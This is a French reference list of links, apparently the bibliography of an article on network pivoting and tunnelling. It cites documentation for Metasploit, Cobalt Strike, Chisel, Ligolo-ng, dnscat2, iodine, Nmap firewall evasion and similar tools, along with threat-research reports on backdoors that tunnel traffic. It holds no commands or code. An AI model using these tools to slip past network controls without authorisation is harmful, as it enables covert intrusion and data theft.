- [5] [Guide de référence Nmap : contourner les restrictions de pare-feu et d’IDS](https://nmap.org/book/man-bypass-firewalls-ids.html)
- [6] [Manuel ssh d’OpenBSD](https://man.openbsd.org/ssh)
- [7] [Manuel sshd_config d’OpenBSD](https://man.openbsd.org/sshd_config)
- [8] [Notes de version d’OpenSSH 9.6](https://www.openssh.org/txt/release-9.6)
- [9] [README de sshuttle](https://raw.githubusercontent.com/sshuttle/sshuttle/master/README.rst)
- [10] [Metasploit : pivotement dans Metasploit](https://docs.metasploit.com/docs/using-metasploit/intermediate/pivoting-in-metasploit.html)
- [11] [Documentation du module socks_proxy de Metasploit](https://raw.githubusercontent.com/rapid7/metasploit-framework/master/documentation/modules/auxiliary/server/socks_proxy.md)
- [12] [Documentation du module autoroute de Metasploit](https://raw.githubusercontent.com/rapid7/metasploit-framework/master/documentation/modules/post/multi/manage/autoroute.md)
- [13] [Cobalt Strike : proxy SOCKS](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/pivoting_socks-proxy.htm)
- [14] [Cobalt Strike : redirection de port inversée](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/pivoting_reverse-port-forward.htm)
- [15] [README de reGeorg](https://raw.githubusercontent.com/sensepost/reGeorg/master/README.md)
- [16] [README de Chisel](https://raw.githubusercontent.com/jpillora/chisel/master/README.md)
- [17] [Guide de démarrage rapide de Ligolo-ng](https://docs.ligolo.ng/Quickstart/)
- [18] [Écouteurs Ligolo-ng](https://docs.ligolo.ng/Listeners/)
- [19] [Hôte local Ligolo-ng](https://docs.ligolo.ng/Localhost/)
- [20] [README de rpivot](https://raw.githubusercontent.com/klsecservices/rpivot/master/README.md)
- [21] [manuel de socat](https://man7.org/linux/man-pages/man1/socat.1.html)
- [22] [manuel de PuTTY Plink](https://the.earth.li/~sgtatham/putty/0.84/htmldoc/Chapter7.html)
- [23] [options de ligne de commande de PuTTY](https://the.earth.li/~sgtatham/putty/0.84/htmldoc/Chapter3.html)
- [24] [commande netsh interface portproxy de Microsoft](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/netsh-interface)
- [25] [README de SocksOverRDP](https://raw.githubusercontent.com/nccgroup/SocksOverRDP/master/README.md)
- [26] [documentation de Proxifier](https://www.proxifier.com/docs/win-v4/)
- [27] [règles de proxification de Proxifier](https://www.proxifier.com/docs/win-v3/rules.htm)
- [28] [manuel d’OpenVPN 2.7](https://openvpn.net/community-docs/community-articles/openvpn-2-7-manual.html)
- [29] [Cntlm](https://cntlm.sourceforge.net/)
- [30] [README de YARP](https://raw.githubusercontent.com/dotnet/yarp/main/README.md)
- [31] [README d’iodine](https://code.kryo.se/iodine/README.html)
- [32] [README de dnscat2](https://raw.githubusercontent.com/iagox86/dnscat2/master/README.md)
- [33] [README de dnscat2-powershell](https://raw.githubusercontent.com/lukebaggett/dnscat2-powershell/master/README.md)
- [34] [README de proxychains-ng](https://raw.githubusercontent.com/rofl0r/proxychains-ng/master/README)
- [35] [proxyresolv](https://github.com/haad/proxychains/blob/master/src/proxyresolv)
- [36] [RFC 1035 : noms de domaine — mise en œuvre et spécification](https://www.rfc-editor.org/rfc/rfc1035)
- [37] [Hans](https://code.gerade.org/hans/)
- [38] [README de ptunnel-ng](https://raw.githubusercontent.com/utoni/ptunnel-ng/master/README.md)
- [39] [interface CLI de l’agent ngrok](https://ngrok.com/docs/agent/cli)
- [40] [interface d’inspection Web de ngrok](https://ngrok.com/docs/agent/web-inspection-interface)
- [41] [hôtes virtuels ngrok](https://ngrok.com/docs/using-ngrok-with/virtualHosts)
- [42] [configuration v2 de l’agent ngrok](https://ngrok.com/docs/agent/config/v2)
- [43] [présentation de Cloudflare Tunnel](https://developers.cloudflare.com/tunnel/)
- [44] [Paramètres d’origine de Cloudflare Tunnel](https://developers.cloudflare.com/tunnel/advanced/origin-parameters/)
- [45] [Configuration de Cloudflare Tunnel](https://developers.cloudflare.com/tunnel/setup/)
- [46] [Fichier de configuration de Cloudflare Tunnel](https://developers.cloudflare.com/cloudflare-one/networks/connectors/cloudflare-tunnel/do-more-with-tunnels/local-management/configuration-file/)
- [47] [Paramètres d’exécution de Cloudflare Tunnel](https://developers.cloudflare.com/tunnel/advanced/run-parameters/)
- [48] [Concepts de frp](https://gofrp.org/en/docs/concepts/)
- [49] [XTCP de frp](https://gofrp.org/en/docs/features/xtcp/)
- [50] [Passerelle de tunnel SSH de frp](https://gofrp.org/en/docs/features/common/ssh/)
- [51] [Documentation sur la mise en réseau de QEMU](https://www.qemu.org/docs/master/system/devices/net.html)
- [52] [README de wstunnel](https://github.com/erebe/wstunnel/blob/main/README.md)
- [53] [Dépôt source de BOFScale de NetSPI](https://github.com/NetSPI/BOFscale)
- [54] [BOFScale : un tailnet frontalé par un CDN à partir d’un BOF-PE](https://www.netspi.com/blog/technical-blog/red-teaming/bofscale-a-cdn-fronted-tailnet-from-a-bof-pe/)
- [55] [Microsoft Learn - Commandes de l’interface de ligne de commande Dev Tunnels](https://learn.microsoft.com/en-us/azure/developer/dev-tunnels/cli-commands)
- [56] [V-E-O/rdp2tcp](https://github.com/V-E-O/rdp2tcp)
- [57] [Fortra Impacket - atexec.py](https://github.com/fortra/impacket/blob/master/examples/atexec.py)
- [58] [APT NightEagle : GhostContainer et tunnellisation](https://securelist.com/tr/nighteagle-apt-ghostcontainer-and-tunneling/121323/)
- [59] [FortiGuard Labs - La porte dérobée Linux ClingSTUN abuse de l’infrastructure STUN publique](https://www.fortinet.com/blog/threat-research/clingstun-linux-backdoor-abuses-public-stun-infrastructure)
- [60] [RFC 8489 - Utilitaires de traversée de session pour la traduction d’adresses réseau (STUN)](https://www.rfc-editor.org/rfc/rfc8489.html)
- [61] [RFC 4787 - Exigences comportementales pour le NAT en UDP unicast](https://www.rfc-editor.org/rfc/rfc4787.html)
- [62] [README de Tailcat](https://github.com/tailscale/tailcat/blob/main/README.md)
- [63] [Malwarebytes - Le logiciel malveillant Kothamine utilise le tailcat de Tailscale pour échapper à la détection réseau](https://www.malwarebytes.com/blog/threat-intel/2026/09/kothamine-malware-uses-tailscales-tailcat-to-evade-network-detection)
- [64] [README de Yggstack](https://github.com/yggdrasil-network/yggstack)
- [65] [Configuration de Yggdrasil : connexion aux pairs](https://yggdrasil-network.github.io/configuration.html)
- [66] [FAQ de Yggdrasil : anonymat et appairage](https://yggdrasil-network.github.io/faq.html)
- [67] [ESET Research : porte dérobée MythicRatatoskr intégrant Yggdrasil](https://www.welivesecurity.com/en/eset-research/mythicratatoskr-yggdrasil-enabled-backdoor-deployed-uac0099-sandworm-collaboration)
- [68] [Check Point Research - Tout ce qui brille n’est pas d’or](https://research.checkpoint.com/2026/not-all-that-glitters-is-gold-tracking-copperdragons-sparrow-framework-around-the-globe/)
